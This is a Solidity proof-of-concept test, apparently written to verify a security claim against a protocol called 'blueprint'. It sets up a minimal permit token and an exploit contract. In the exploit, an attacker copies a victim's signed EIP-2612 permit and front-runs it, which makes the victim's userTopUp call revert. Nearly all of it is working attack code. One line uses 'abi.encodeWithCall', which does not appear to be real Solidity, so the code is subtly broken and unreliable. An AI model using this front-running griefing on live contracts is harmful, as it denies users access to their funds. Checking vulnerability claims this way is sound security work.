// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

// Minimal EIP-2612 token reached only through real calls.
contract PermitToken_9111_L02b1b2_r3 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    mapping(address => uint256) public nonces;
    bytes32 public constant PERMIT_TYPEHASH =
        keccak256("Permit(address owner,address spender,uint256 value,uint256 nonce,uint256 deadline)");
    bytes32 public immutable DOMAIN_SEPARATOR;

    constructor() {
        DOMAIN_SEPARATOR = keccak256(
            abi.encode(
                keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),
                keccak256("PermitToken"),
                keccak256("1"),
                block.chainid,
                address(this)
            )
        );
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;
        return true;
    }

    function permitDigest(address owner, address spender, uint256 value, uint256 deadline)
        public
        view
        returns (bytes32)
    {
        return keccak256(
            abi.encodePacked(
                "\x19\x01",
                DOMAIN_SEPARATOR,
                keccak256(abi.encode(PERMIT_TYPEHASH, owner, spender, value, nonces[owner], deadline))
            )
        );
    }

    function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s)
        external
    {
        require(block.timestamp <= deadline, "expired");
        address recovered = ecrecover(permitDigest(owner, spender, value, deadline), v, r, s);
        require(recovered != address(0) && recovered == owner, "invalid sig");
        nonces[owner]++;
        allowance[owner][spender] = value;
    }
}

contract Exploit_9111_L02b1b2_r3 is ExhibitHarness {
    PermitToken_9111_L02b1b2_r3 internal token;
    address internal victim;
    address internal attacker;
    uint256 internal constant AMOUNT = 100e18;
    uint256 internal constant DEADLINE_OFFSET = 1 days;

    function exploit() internal override {
        uint256 pk = 0xB0B;
        victim = vm.addr(pk);
        attacker = address(0xA11CE);
        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        token = new PermitToken_9111_L02b1b2_r3();
        _measureToken(address(token));

        // Realistic protocol state via admin calls.
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), AMOUNT);
        token.mint(victim, 1000e18);

        uint256 deadline = block.timestamp + DEADLINE_OFFSET;

        // Round 1: victim signs permit; attacker front-runs it with the copied (v,r,s).
        (uint8 v, bytes32 r, bytes32 s) = _signPermit(pk, deadline);
        _frontRunPermit(v, r, s, deadline);

        // Victim's own permit replay now reverts (nonce consumed)...
        vm.prank(victim);
        (bool replayOk, ) = address(token).call(
            abi.encodeWithCall(PermitToken_9111_L02b1b2_r3.permit, victim, address(blueprint), AMOUNT, deadline, v, r, s)
        );
        assertFalse(replayOk, "replayed permit should fail");

        // Round 2 (hypothesis): victim signs a FRESH nonce and retries userTopUp.
        // Attacker front-runs the new permit too.
        (v, r, s) = _signPermit(pk, deadline);
        _frontRunPermit(v, r, s, deadline);

        vm.prank(victim);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature("userTopUp(address,uint256)", address(token), AMOUNT)
        );

        // Assert the claimed harmful outcome: permanent DoS of userTopUp.
        // If the victim's fresh-nonce retry succeeds, the claim's permanence
        // assumption is false and this assertion fails (refuting the claim).
        assertFalse(ok, "victim should be permanently DoSed");
        assertEq(token.balanceOf(feeWallet), 0, "no funds should reach fee wallet");
    }

    function _signPermit(uint256 pk, uint256 deadline) internal view returns (uint8 v, bytes32 r, bytes32 s) {
        bytes32 digest = token.permitDigest(victim, address(blueprint), AMOUNT, deadline);
        (v, r, s) = vm.sign(pk, digest);
    }

    function _frontRunPermit(uint8 v, bytes32 r, bytes32 s, uint256 deadline) internal {
        vm.prank(attacker);
        token.permit(victim, address(blueprint), AMOUNT, deadline, v, r, s);
    }
}
